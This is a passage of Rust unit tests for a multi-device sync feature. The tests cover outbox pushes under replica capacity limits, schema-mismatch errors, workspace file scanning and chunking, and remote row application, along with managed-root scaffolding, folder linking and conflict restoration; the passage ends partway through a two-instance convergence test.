             VALUES (?1, 'file_bodies', 'project:ws-1:large_file.txt:0', 'insert', ?2, '1000:0:d1', 0, 1000000)",
            params![target_id, large_row],
        )
        .unwrap();

        // 2. file_bodies with small body (< 1 MB)
        let small_body = "small content";
        let small_row = serde_json::json!({
            "scope": "project",
            "scope_id": "ws-1",
            "rel_path": "small_file.txt",
            "body": small_body,
        })
        .to_string();
        conn.execute(
            "INSERT INTO sync_outbox (target_id, table_name, row_key, op, row, hlc, pushed, created_at) \
             VALUES (?1, 'file_bodies', 'project:ws-1:small_file.txt:0', 'insert', ?2, '1000:0:d1', 0, 1000000)",
            params![target_id, small_row],
        )
        .unwrap();

        // 3. normal workspace row
        conn.execute(
            "INSERT INTO sync_outbox (target_id, table_name, row_key, op, row, hlc, pushed, created_at) \
             VALUES (?1, 'workspaces', 'ws-allowed', 'insert', '{\"name\":\"Allowed WS\"}', '1000:0:d1', 0, 1000000)",
            params![target_id],
        )
        .unwrap();

        let pushed = sync_push(&conn, target_id, &transport, 10).unwrap();
        // At 90%: file_bodies > 1MB is skipped; small file and workspace are pushed
        assert_eq!(
            pushed, 2,
            "Only small file and workspace should be pushed to replica at 90% capacity"
        );

        // Assert skipped large file remains queued (pushed = 0 per Item 6)
        let unpushed: i64 = conn
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE target_id = ?1 AND pushed = 0",
                params![target_id],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(
            unpushed, 1,
            "Skipped file > 1MB must remain queued with pushed = 0 at >= 90% capacity"
        );

        // Verify replica received only the allowed items
        {
            let replica_conn = transport.replica.lock().unwrap();
            let small_file_exists: i64 = replica_conn
                .query_row(
                    "SELECT count(*) FROM file_bodies WHERE _sid = 'project:ws-1:small_file.txt:0'",
                    [],
                    |r| r.get(0),
                )
                .unwrap_or(0);
            assert_eq!(small_file_exists, 1);

            let large_file_exists: i64 = replica_conn
                .query_row(
                    "SELECT count(*) FROM file_bodies WHERE _sid = 'project:ws-1:large_file.txt:0'",
                    [],
                    |r| r.get(0),
                )
                .unwrap_or(0);
            assert_eq!(
                large_file_exists, 0,
                "Large file (> 1 MB) must not be pushed to replica at 90%"
            );
        }

        // When usage drops below 90% (e.g. 40%), retry push
        transport.set_simulated_mirror_size(4_000_000);
        let retried_pushed = sync_push(&conn, target_id, &transport, 10).unwrap();
        assert_eq!(retried_pushed, 1, "Queued large file must be pushed once mirror capacity drops");

        let unpushed_after: i64 = conn
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE target_id = ?1 AND pushed = 0",
                params![target_id],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(unpushed_after, 0, "All items must be pushed now");

        let replica_conn = transport.replica.lock().unwrap();
        let large_file_now: i64 = replica_conn
            .query_row(
                "SELECT count(*) FROM file_bodies WHERE _sid = 'project:ws-1:large_file.txt:0'",
                [],
                |r| r.get(0),
            )
            .unwrap_or(0);
        assert_eq!(large_file_now, 1, "Large file must now be in replica");
    }

    #[test]
    fn test_replica_schema_shape_mismatch_fails_with_clear_error() {
        let conn = setup_test_db();
        let target_id = "test-schema-mismatch";
        sync_init(&conn, target_id, "mach-shape").unwrap();
        conn.execute(
            "UPDATE sync_state SET enabled = 1, paused = 0 WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        // Create an incompatible replica: workspaces table has wrong shape (missing _sid and sync columns, like old userdb)
        let replica = Connection::open_in_memory().unwrap();
        replica.execute_batch("
            CREATE TABLE sync_meta (key TEXT PRIMARY KEY, value TEXT NOT NULL);
            INSERT INTO sync_meta VALUES ('schema_version', '1');
            CREATE TABLE sync_changes (seq INTEGER PRIMARY KEY, table_name TEXT, row_key TEXT, hlc TEXT, device_id TEXT, op TEXT, created_at INTEGER);
            CREATE TABLE workspaces (id INTEGER PRIMARY KEY, name TEXT);
        ").unwrap();

        let transport = FakeTransport::new(replica);

        // sync_push must fail with clear error indicating missing sync metadata column
        let push_err = sync_push(&conn, target_id, &transport, 10).unwrap_err();
        assert!(
            push_err.contains("Remote table 'workspaces' schema shape mismatch"),
            "Error must clearly indicate table and shape mismatch: {push_err}"
        );
        assert!(
            push_err.contains("missing required sync metadata column '_sid'"),
            "Error must specify the missing column: {push_err}"
        );

        // sync_pull must also fail with the exact same clear error
        let pull_err = sync_pull(&conn, target_id, &transport, 10).unwrap_err();
        assert!(
            pull_err.contains("Remote table 'workspaces' schema shape mismatch"),
            "Pull error must clearly indicate table and shape mismatch: {pull_err}"
        );

        // sync status must record the error in last_error
        let status = get_device_sync_full_status(&conn, Some(target_id), true).unwrap();
        assert!(status.error_message.is_some());
        assert_eq!(status.error_message.unwrap(), push_err);
    }

    #[test]
    fn test_scan_workspace_file_bodies_detects_new_and_modified_files() {
        let conn = setup_test_db();
        let target_id = "test-target-scan";
        let device_id = "test-device-scan";
        sync_enable(&conn, target_id, device_id).unwrap();

        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path().to_str().unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Scan WS', ?1)",
            params![ws_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        // Create .superconsole/agents/lead/agent.md
        let agent_dir = temp_dir.path().join(".superconsole").join("agents").join("lead");
        std::fs::create_dir_all(&agent_dir).unwrap();
        let agent_file = agent_dir.join("agent.md");
        std::fs::write(
            &agent_file,
            "---\nname: lead\ndisplay_name: Lead Bot\nbot: true\n---\nYou are the lead bot.",
        )
        .unwrap();

        // Create .superconsole/skills/code/SKILL.md
        let skill_dir = temp_dir.path().join(".superconsole").join("skills").join("code");
        std::fs::create_dir_all(&skill_dir).unwrap();
        let skill_file = skill_dir.join("SKILL.md");
        std::fs::write(&skill_file, "# Code skill\nInstructions here.").unwrap();

        // 1. Initial scan
        let res = scan_workspace_file_bodies(&conn, ws_id, temp_dir.path()).unwrap();
        assert_eq!(res.files_scanned, 2);
        assert_eq!(res.files_upserted, 2);
        assert_eq!(res.files_deleted, 0);

        // Verify rows in file_bodies
        let (kind, owner, chunk): (String, String, i64) = conn
            .query_row(
                "SELECT kind, owner, chunk FROM file_bodies WHERE scope = 'project' AND scope_id = ?1 AND rel_path = 'agents/lead/agent.md'",
                params![ws_id.to_string()],
                |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
            )
            .unwrap();
        assert_eq!(kind, "agent");
        assert_eq!(owner, "lead");
        assert_eq!(chunk, 0);

        let (skill_kind, skill_owner): (String, String) = conn
            .query_row(
                "SELECT kind, owner FROM file_bodies WHERE scope = 'project' AND scope_id = ?1 AND rel_path = 'skills/code/SKILL.md'",
                params![ws_id.to_string()],
                |r| Ok((r.get(0)?, r.get(1)?)),
            )
            .unwrap();
        assert_eq!(skill_kind, "skill");
        assert_eq!(skill_owner, "code");

        // 2. Rescan without changes: change detection skips redundant upserts
        let res2 = scan_workspace_file_bodies(&conn, ws_id, temp_dir.path()).unwrap();
        assert_eq!(res2.files_scanned, 2);
        assert_eq!(res2.files_upserted, 0);

        // 3. Modify agent file on disk
        std::fs::write(&agent_file, "---\nname: lead\ndisplay_name: Lead Bot V2\nbot: true\n---\nModified body.").unwrap();
        let res3 = scan_workspace_file_bodies(&conn, ws_id, temp_dir.path()).unwrap();
        assert_eq!(res3.files_scanned, 2);
        assert_eq!(res3.files_upserted, 1);
    }

    #[test]
    fn test_scan_workspace_file_bodies_chunking_over_256kb() {
        let conn = setup_test_db();
        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path().to_str().unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Chunk WS', ?1)",
            params![ws_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        // 300 KB file (over 256 KB threshold, under 1 MB limit)
        let wiki_dir = temp_dir.path().join(".superconsole").join("wiki");
        std::fs::create_dir_all(&wiki_dir).unwrap();
        let big_file = wiki_dir.join("large.md");
        let content = "a".repeat(300 * 1024);
        std::fs::write(&big_file, &content).unwrap();

        let res = scan_workspace_file_bodies(&conn, ws_id, temp_dir.path()).unwrap();
        assert_eq!(res.files_scanned, 1);
        assert_eq!(res.files_upserted, 1);
        assert_eq!(res.chunks_created, 2);

        let chunks: Vec<(i64, usize)> = conn
            .prepare("SELECT chunk, length(body) FROM file_bodies WHERE rel_path = 'wiki/large.md' ORDER BY chunk ASC")
            .unwrap()
            .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))
            .unwrap()
            .flatten()
            .collect();

        assert_eq!(chunks.len(), 2);
        assert_eq!(chunks[0].0, 0);
        assert_eq!(chunks[0].1, 256 * 1024);
        assert_eq!(chunks[1].0, 1);
        assert_eq!(chunks[1].1, (300 - 256) * 1024);
    }

    #[test]
    fn test_scan_workspace_file_bodies_skips_over_1mb() {
        let conn = setup_test_db();
        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path().to_str().unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Limit WS', ?1)",
            params![ws_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        let wiki_dir = temp_dir.path().join(".superconsole").join("wiki");
        std::fs::create_dir_all(&wiki_dir).unwrap();
        let huge_file = wiki_dir.join("huge.md");
        // 1.2 MB file (> 1 MB limit)
        let content = "x".repeat(1_200_000);
        std::fs::write(&huge_file, &content).unwrap();

        let res = scan_workspace_file_bodies(&conn, ws_id, temp_dir.path()).unwrap();
        assert_eq!(res.files_scanned, 1);
        assert_eq!(res.files_skipped_size, 1);
        assert_eq!(res.files_upserted, 0);

        let count: i64 = conn
            .query_row(
                "SELECT count(*) FROM file_bodies WHERE rel_path = 'wiki/huge.md'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(count, 0, "Files exceeding 1 MB must not be entered into file_bodies");
    }

    #[test]
    fn test_scan_workspace_file_bodies_skips_invalid_characters() {
        let conn = setup_test_db();
        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path().to_str().unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Invalid WS', ?1)",
            params![ws_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        let wiki_dir = temp_dir.path().join(".superconsole").join("wiki");
        std::fs::create_dir_all(&wiki_dir).unwrap();
        // Colon is valid on Unix filesystem, but invalid on Windows
        let invalid_file = wiki_dir.join("invalid:name.md");
        std::fs::write(&invalid_file, "invalid name content").unwrap();

        let res = scan_workspace_file_bodies(&conn, ws_id, temp_dir.path()).unwrap();
        assert_eq!(res.files_skipped_invalid_path, 1);
        assert_eq!(res.files_upserted, 0);

        let count: i64 = conn
            .query_row(
                "SELECT count(*) FROM file_bodies WHERE rel_path LIKE '%invalid:name%'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(count, 0, "Files with invalid Windows path characters must be skipped");
    }

    #[test]
    fn test_scan_workspace_file_bodies_detects_disk_deletion() {
        let conn = setup_test_db();
        let target_id = "test-target-del";
        let device_id = "test-device-del";
        sync_enable(&conn, target_id, device_id).unwrap();

        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path().to_str().unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Del WS', ?1)",
            params![ws_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        let wiki_dir = temp_dir.path().join(".superconsole").join("wiki");
        std::fs::create_dir_all(&wiki_dir).unwrap();
        let doc_file = wiki_dir.join("notes.md");
        std::fs::write(&doc_file, "# Temporary Notes").unwrap();

        let res = scan_workspace_file_bodies(&conn, ws_id, temp_dir.path()).unwrap();
        assert_eq!(res.files_upserted, 1);

        // Delete from disk
        std::fs::remove_file(&doc_file).unwrap();

        // Rescan detects deletion
        let res2 = scan_workspace_file_bodies(&conn, ws_id, temp_dir.path()).unwrap();
        assert_eq!(res2.files_deleted, 1);

        let count: i64 = conn
            .query_row(
                "SELECT count(*) FROM file_bodies WHERE rel_path = 'wiki/notes.md'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(count, 0);

        // Verify delete tombstone in outbox
        let tombstone_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE table_name = 'file_bodies' AND op = 'delete'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(tombstone_count, 1, "Disk deletion must fire delete trigger and record outbox tombstone");
    }

    #[test]
    fn test_apply_file_body_atomically_hooks_non_executable() {
        let temp_dir = tempfile::tempdir().unwrap();
        let hook_path = temp_dir.path().join(".superconsole").join("hooks").join("test-hook.sh");

        // Write hook script with executable mode 0o755
        write_file_body_atomically(
            &hook_path,
            b"#!/bin/sh\necho 'hello'",
            0o755,
            "hook",
            "hooks/test-hook.sh",
        )
        .unwrap();

        assert!(hook_path.exists());
        let content = std::fs::read_to_string(&hook_path).unwrap();
        assert_eq!(content, "#!/bin/sh\necho 'hello'");

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let meta = std::fs::metadata(&hook_path).unwrap();
            let mode = meta.permissions().mode();
            assert_eq!(
                mode & 0o111,
                0,
                "Hook scripts must apply non-executable on receiving device (got {:o})",
                mode
            );
        }
    }

    #[test]
    fn test_apply_agent_md_updates_agents_table() {
        let conn = setup_test_db();
        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path().to_str().unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Agent WS', ?1)",
            params![ws_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        // Pre-insert an agent in the agents table with default name
        conn.execute(
            "INSERT INTO agents (id, workspace_id, name, display_name, label, description, is_bot) \
             VALUES ('1:helper', ?1, 'helper', 'Old Helper', 'Old Label', 'Old Desc', 0)",
            params![ws_id],
        )
        .unwrap();

        // Agent content with frontmatter
        let agent_content = "---\nname: helper\ndisplay_name: Super Helper\nlabel: AI Assistant\nbot: true\ndescription: Updated bot description\n---\nPrompt instructions.";
        let mut data = serde_json::Map::new();
        data.insert("scope".to_string(), serde_json::json!("project"));
        data.insert("scope_id".to_string(), serde_json::json!(ws_id.to_string()));
        data.insert("rel_path".to_string(), serde_json::json!("agents/helper/agent.md"));
        data.insert("kind".to_string(), serde_json::json!("agent"));
        data.insert("owner".to_string(), serde_json::json!("helper"));
        data.insert("mode".to_string(), serde_json::json!(420));

        // Insert row in file_bodies first (as apply_remote_row does)
        conn.execute(
            "INSERT INTO file_bodies (scope, scope_id, rel_path, chunk, body, encoding, kind, owner, sha256, mode) \
             VALUES ('project', ?1, 'agents/helper/agent.md', 0, ?2, 'utf8', 'agent', 'helper', '', 420)",
            params![ws_id.to_string(), agent_content],
        )
        .unwrap();

        apply_file_body_to_disk(&conn, &data).unwrap();

        // Verify written to disk
        let disk_file = temp_dir.path().join(".superconsole").join("agents").join("helper").join("agent.md");
        assert!(disk_file.exists());
        let disk_text = std::fs::read_to_string(&disk_file).unwrap();
        assert_eq!(disk_text, agent_content);

        // Verify agents table updated
        let (display_name, label, desc, is_bot): (String, String, String, i64) = conn
            .query_row(
                "SELECT display_name, label, description, is_bot FROM agents WHERE workspace_id = ?1 AND name = 'helper'",
                params![ws_id],
                |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?)),
            )
            .unwrap();

        assert_eq!(display_name, "Super Helper");
        assert_eq!(label, "AI Assistant");
        assert_eq!(desc, "Updated bot description");
        assert_eq!(is_bot, 1);
    }

    #[test]
    fn test_apply_remote_row_file_bodies_upsert_and_delete() {
        let conn = setup_test_db();
        let target_id = "test-target-remote-file";
        let device_id = "test-device-remote-file";
        sync_enable(&conn, target_id, device_id).unwrap();

        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path().to_str().unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path) VALUES ('Remote File WS', ?1)",
            params![ws_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        // 1. Simulate incoming MirrorRow for file_bodies
        let file_body = "# Remote Documentation\nSynced from another device.";
        let full_sha = format!("{:x}", Sha256::digest(file_body.as_bytes()));
        let mut row_data = serde_json::Map::new();
        row_data.insert("scope".to_string(), serde_json::json!("project"));
        row_data.insert("scope_id".to_string(), serde_json::json!(ws_id.to_string()));
        row_data.insert("rel_path".to_string(), serde_json::json!("wiki/remote.md"));
        row_data.insert("chunk".to_string(), serde_json::json!(0));
        row_data.insert("body".to_string(), serde_json::json!(file_body));
        row_data.insert("encoding".to_string(), serde_json::json!("utf8"));
        row_data.insert("kind".to_string(), serde_json::json!("wiki"));
        row_data.insert("owner".to_string(), serde_json::json!(""));
        row_data.insert("sha256".to_string(), serde_json::json!(full_sha));
        row_data.insert("mode".to_string(), serde_json::json!(420));
        row_data.insert("updated_at".to_string(), serde_json::json!("2026-10-18T00:00:00Z"));

        let sid = format!("project:{}:wiki/remote.md:0", ws_id);
        let mirror_row = MirrorRow {
            sid: sid.clone(),
            hlc: "1000:0:other-dev".to_string(),
            device_id: "other-dev".to_string(),
            deleted: false,
            data: row_data,
        };

        apply_remote_row(&conn, "file_bodies", &mirror_row, device_id).unwrap();

        // Verify inserted in SQLite
        let db_body: String = conn
            .query_row(
                "SELECT body FROM file_bodies WHERE scope = 'project' AND scope_id = ?1 AND rel_path = 'wiki/remote.md'",
                params![ws_id.to_string()],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(db_body, file_body);

        // Verify written to disk
        let disk_file = temp_dir.path().join(".superconsole").join("wiki").join("remote.md");
        assert!(disk_file.exists(), "File must be written to disk when remote row is applied");
        assert_eq!(std::fs::read_to_string(&disk_file).unwrap(), file_body);

        // 2. Simulate incoming delete for this file
        let delete_row = MirrorRow {
            sid: sid.clone(),
            hlc: "1001:0:other-dev".to_string(),
            device_id: "other-dev".to_string(),
            deleted: true,
            data: serde_json::Map::new(),
        };

        apply_remote_row(&conn, "file_bodies", &delete_row, device_id).unwrap();

        // Verify row deleted from SQLite
        let remaining_db: i64 = conn
            .query_row(
                "SELECT count(*) FROM file_bodies WHERE scope = 'project' AND scope_id = ?1 AND rel_path = 'wiki/remote.md'",
                params![ws_id.to_string()],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(remaining_db, 0);

        // Verify file deleted from disk
        assert!(!disk_file.exists(), "File must be removed from disk when remote delete row is applied");
    }

    #[test]
    fn test_managed_root_scaffold_on_workspace_sync() {
        let conn = setup_test_db();
        let target_id = "test-target-managed";
        let device_id = "test-device-managed";
        sync_enable(&conn, target_id, device_id).unwrap();

        let temp_data_dir = tempfile::tempdir().unwrap();
        std::env::set_var("SUPERCONSOLE_DATA_DIR", temp_data_dir.path());

        // Remote workspace with path from another device that doesn't exist locally
        let mut row_data = serde_json::Map::new();
        row_data.insert("name".to_string(), serde_json::json!("Alice Remote Project"));
        row_data.insert("path".to_string(), serde_json::json!("/Users/alice/projects/superconsole"));
        row_data.insert("cli".to_string(), serde_json::json!("claude"));
        row_data.insert("organization_id".to_string(), serde_json::json!(1));

        let remote_ws = MirrorRow {
            sid: "ws-alice-1".to_string(),
            hlc: "1000:0:alice-dev".to_string(),
            device_id: "alice-dev".to_string(),
            deleted: false,
            data: row_data,
        };

        apply_remote_row(&conn, "workspaces", &remote_ws, device_id).unwrap();

        // Local SQLite must have the workspace with managed root path and root_kind = 'managed'
        let (local_path, root_kind): (String, String) = conn
            .query_row(
                "SELECT path, root_kind FROM workspaces w JOIN sync_row_ids s ON w.id = s.local_pk WHERE s.table_name = 'workspaces' AND s.sync_id = 'ws-alice-1'",
                [],
                |r| Ok((r.get(0)?, r.get(1)?)),
            )
            .unwrap();

        assert_eq!(root_kind, "managed", "Root kind must be 'managed' when project arrives with no local folder");
        let expected_path = std::fs::canonicalize(temp_data_dir.path())
            .unwrap()
            .join("projects")
            .join("ws-alice-1");
        assert_eq!(local_path, expected_path.to_string_lossy());

        // Verify subdirectories scaffolded
        assert!(expected_path.join(".superconsole").join("agents").is_dir());
        assert!(expected_path.join(".superconsole").join("skills").is_dir());
        assert!(expected_path.join(".superconsole").join("wiki").is_dir());
        assert!(expected_path.join(".superconsole").join("memory").is_dir());

        std::env::remove_var("SUPERCONSOLE_DATA_DIR");
    }

    #[test]
    fn test_apply_remote_row_never_overwrites_local_path_or_root_kind() {
        let conn = setup_test_db();
        let target_id = "test-target-overlay";
        let device_id = "test-device-overlay";
        sync_enable(&conn, target_id, device_id).unwrap();

        // Insert local workspace
        conn.execute(
            "INSERT INTO workspaces (name, path, root_kind) VALUES ('Local Project', '/my/local/repo', 'linked')",
            [],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        conn.execute(
            "INSERT OR REPLACE INTO sync_row_ids (table_name, local_pk, sync_id, created_at) VALUES ('workspaces', ?1, 'ws-overlay-1', 1000)",
            params![ws_id],
        )
        .unwrap();

        // Remote update arrives with remote path and remote root_kind
        let mut row_data = serde_json::Map::new();
        row_data.insert("name".to_string(), serde_json::json!("Updated Project Name"));
        row_data.insert("path".to_string(), serde_json::json!("/completely/different/remote/path"));
        row_data.insert("root_kind".to_string(), serde_json::json!("managed"));

        let remote_update = MirrorRow {
            sid: "ws-overlay-1".to_string(),
            hlc: "2000:0:other-dev".to_string(),
            device_id: "other-dev".to_string(),
            deleted: false,
            data: row_data,
        };

        apply_remote_row(&conn, "workspaces", &remote_update, device_id).unwrap();

        // Verify name was updated but path and root_kind were preserved!
        let (name, path, root_kind): (String, String, String) = conn
            .query_row(
                "SELECT name, path, root_kind FROM workspaces WHERE id = ?1",
                params![ws_id],
                |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
            )
            .unwrap();

        assert_eq!(name, "Updated Project Name");
        assert_eq!(path, "/my/local/repo", "Local path must NEVER be overwritten by incoming sync");
        assert_eq!(root_kind, "linked", "Local root_kind must NEVER be overwritten by incoming sync");
    }

    #[test]
    fn test_link_workspace_folder_merges_files() {
        let conn = setup_test_db();
        let target_id = "test-target-link";
        let device_id = "test-device-link";
        sync_enable(&conn, target_id, device_id).unwrap();

        let managed_dir = tempfile::tempdir().unwrap();
        let managed_path = managed_dir.path().to_str().unwrap();

        // Create managed root files
        let agent_dir = managed_dir.path().join(".superconsole").join("agents").join("lead");
        std::fs::create_dir_all(&agent_dir).unwrap();
        std::fs::write(agent_dir.join("agent.md"), "---\nname: lead\n---").unwrap();

        let wiki_dir = managed_dir.path().join(".superconsole").join("wiki");
        std::fs::create_dir_all(&wiki_dir).unwrap();
        std::fs::write(wiki_dir.join("guide.md"), "# Architecture Guide").unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path, root_kind) VALUES ('Link Test', ?1, 'managed')",
            params![managed_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        conn.execute(
            "INSERT OR REPLACE INTO sync_row_ids (table_name, local_pk, sync_id, created_at) VALUES ('workspaces', ?1, 'ws-link-sid', 1000)",
            params![ws_id],
        )
        .unwrap();

        // New destination folder (simulating repo clone)
        let repo_dir = tempfile::tempdir().unwrap();

        let link_res = link_workspace_folder(&conn, ws_id, repo_dir.path()).unwrap();
        assert_eq!(link_res.files_merged, 2);
        assert_eq!(link_res.conflicts_recorded, 0);

        // Assert files exist in destination folder
        assert!(repo_dir.path().join(".superconsole").join("agents").join("lead").join("agent.md").exists());
        assert!(repo_dir.path().join(".superconsole").join("wiki").join("guide.md").exists());

        // Assert DB updated to linked
        let (path, root_kind): (String, String) = conn
            .query_row(
                "SELECT path, root_kind FROM workspaces WHERE id = ?1",
                params![ws_id],
                |r| Ok((r.get(0)?, r.get(1)?)),
            )
            .unwrap();

        assert_eq!(root_kind, "linked");
        let expected_repo = repo_dir.path().canonicalize().unwrap().to_string_lossy().to_string();
        assert_eq!(path, expected_repo);
    }

    #[test]
    fn test_link_workspace_folder_newer_wins_and_loser_recorded_in_conflicts() {
        let conn = setup_test_db();
        let target_id = "test-target-conflict";
        let device_id = "test-device-conflict";
        sync_enable(&conn, target_id, device_id).unwrap();

        let folder_a = tempfile::tempdir().unwrap();
        let folder_b = tempfile::tempdir().unwrap();

        // Folder A has older file
        let a_wiki = folder_a.path().join(".superconsole").join("wiki");
        std::fs::create_dir_all(&a_wiki).unwrap();
        let file_a = a_wiki.join("conflict.md");
        std::fs::write(&file_a, "Old managed content").unwrap();

        // Sleep briefly to ensure mtime difference
        std::thread::sleep(std::time::Duration::from_millis(50));

        // Folder B has newer file
        let b_wiki = folder_b.path().join(".superconsole").join("wiki");
        std::fs::create_dir_all(&b_wiki).unwrap();
        let file_b = b_wiki.join("conflict.md");
        std::fs::write(&file_b, "New linked content").unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path, root_kind) VALUES ('Conflict WS', ?1, 'managed')",
            params![folder_a.path().to_str().unwrap()],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        conn.execute(
            "INSERT OR REPLACE INTO sync_row_ids (table_name, local_pk, sync_id, created_at) VALUES ('workspaces', ?1, 'ws-conf-1', 1000)",
            params![ws_id],
        )
        .unwrap();

        let link_res = link_workspace_folder(&conn, ws_id, folder_b.path()).unwrap();
        assert_eq!(link_res.files_merged, 1);
        assert_eq!(link_res.conflicts_recorded, 1);

        // Newer content in B must be preserved
        let merged_content = std::fs::read_to_string(&file_b).unwrap();
        assert_eq!(merged_content, "New linked content");

        // Loser from A must be recorded in sync_conflicts
        let conflicts = list_sync_conflicts(&conn).unwrap();
        assert_eq!(conflicts.len(), 1);
        assert_eq!(conflicts[0].table_name, "file_bodies");
        assert_eq!(conflicts[0].losing_row, "Old managed content");
        assert_eq!(conflicts[0].resolved, false);
    }

    #[test]
    fn test_restore_sync_conflict() {
        let conn = setup_test_db();
        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path().to_str().unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path, root_kind) VALUES ('Restore WS', ?1, 'linked')",
            params![ws_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        let wiki_dir = temp_dir.path().join(".superconsole").join("wiki");
        std::fs::create_dir_all(&wiki_dir).unwrap();
        let doc_file = wiki_dir.join("doc.md");
        std::fs::write(&doc_file, "Current winning text").unwrap();

        // Insert a conflict row with the old loser text
        let conflict_id = ulid::Ulid::new().to_string();
        conn.execute(
            "INSERT INTO sync_conflicts (id, target_id, table_name, row_key, winning_hlc, losing_hlc, losing_row, resolved, created_at) \
             VALUES (?1, 'tgt-1', 'file_bodies', ?2, '2000:0:dev1', '1000:0:dev2', 'Restored losing text', 0, 1000)",
            params![conflict_id, format!("project:{}:wiki/doc.md", ws_id)],
        )
        .unwrap();

        // Restore conflict
        restore_sync_conflict(&conn, &conflict_id).unwrap();

        // Verify conflict marked resolved
        let resolved: i64 = conn
            .query_row(
                "SELECT resolved FROM sync_conflicts WHERE id = ?1",
                params![conflict_id],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(resolved, 1);

        // Verify file on disk restored to the loser's text
        let restored_content = std::fs::read_to_string(&doc_file).unwrap();
        assert_eq!(restored_content, "Restored losing text");
    }

    #[test]
    fn test_two_instances_managed_root_sync_convergence() {
        // Instance A: Desktop with the repo
        let conn_a = setup_test_db();
        let replica_conn = Connection::open_in_memory().unwrap();
        provision_replica(&replica_conn, &conn_a).unwrap();
        let transport = Arc::new(FakeTransport::new(replica_conn));

        let target_id = "target-shared";
        let device_a = "device-desktop-a";
        sync_enable(&conn_a, target_id, device_a).unwrap();

        let repo_dir = tempfile::tempdir().unwrap();
        let repo_path = repo_dir.path().to_str().unwrap();

        conn_a.execute(
            "INSERT INTO workspaces (name, path, root_kind) VALUES ('Shared Repo', ?1, 'linked')",
            params![repo_path],
        )
        .unwrap();
        let ws_id_a = conn_a.last_insert_rowid();

        // Instance A creates SOUL.md, MEMORY.md, and agents/lead/agent.md
        let superconsole_a = repo_dir.path().join(".superconsole");
        std::fs::create_dir_all(superconsole_a.join("agents").join("lead")).unwrap();
        std::fs::write(superconsole_a.join("agents").join("lead").join("agent.md"), "---\nname: lead\n---\nPrompt instructions.").unwrap();
        std::fs::write(superconsole_a.join("SOUL.md"), "# Assistant Soul").unwrap();
        std::fs::write(superconsole_a.join("MEMORY.md"), "Original memory content from device A").unwrap();

        // Instance A scans and pushes to transport
        scan_workspace_file_bodies(&conn_a, ws_id_a, repo_dir.path()).unwrap();
        let pushed_a = sync_push(&conn_a, target_id, transport.as_ref(), 100).unwrap();
        assert!(pushed_a >= 3, "Instance A must push workspace and files to replica");

        // Instance B: Second machine without repo (separate DB, separate app data dir)
        let conn_b = setup_test_db();
        let device_b = "device-desktop-b";
        sync_enable(&conn_b, target_id, device_b).unwrap();

        let b_data_dir = tempfile::tempdir().unwrap();
        std::env::set_var("SUPERCONSOLE_DATA_DIR", b_data_dir.path());

        // Instance B pulls from shared replica
        let pulled_b = sync_pull(&conn_b, target_id, transport.as_ref(), 100).unwrap();
        assert!(pulled_b >= 3, "Instance B must pull workspace and files from replica");

        // Assert Instance B created a managed root and wrote files to disk
        let (path_b, root_kind_b, ws_id_b): (String, String, i64) = conn_b
            .query_row(
                "SELECT path, root_kind, id FROM workspaces WHERE name = 'Shared Repo'",
                [],
                |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
            )
            .unwrap();

        assert_eq!(root_kind_b, "managed");
        let b_managed_dir = PathBuf::from(&path_b);
        assert!(b_managed_dir.is_dir());

        let memory_b_path = b_managed_dir.join(".superconsole").join("MEMORY.md");
        assert!(memory_b_path.exists(), "Instance B must have MEMORY.md on disk in managed root");
        assert_eq!(std::fs::read_to_string(&memory_b_path).unwrap(), "Original memory content from device A");

        // Instance B edits MEMORY.md in its managed root
        std::fs::write(&memory_b_path, "Updated memory edited on device B managed root").unwrap();

        // Instance B scans and pushes edit to transport
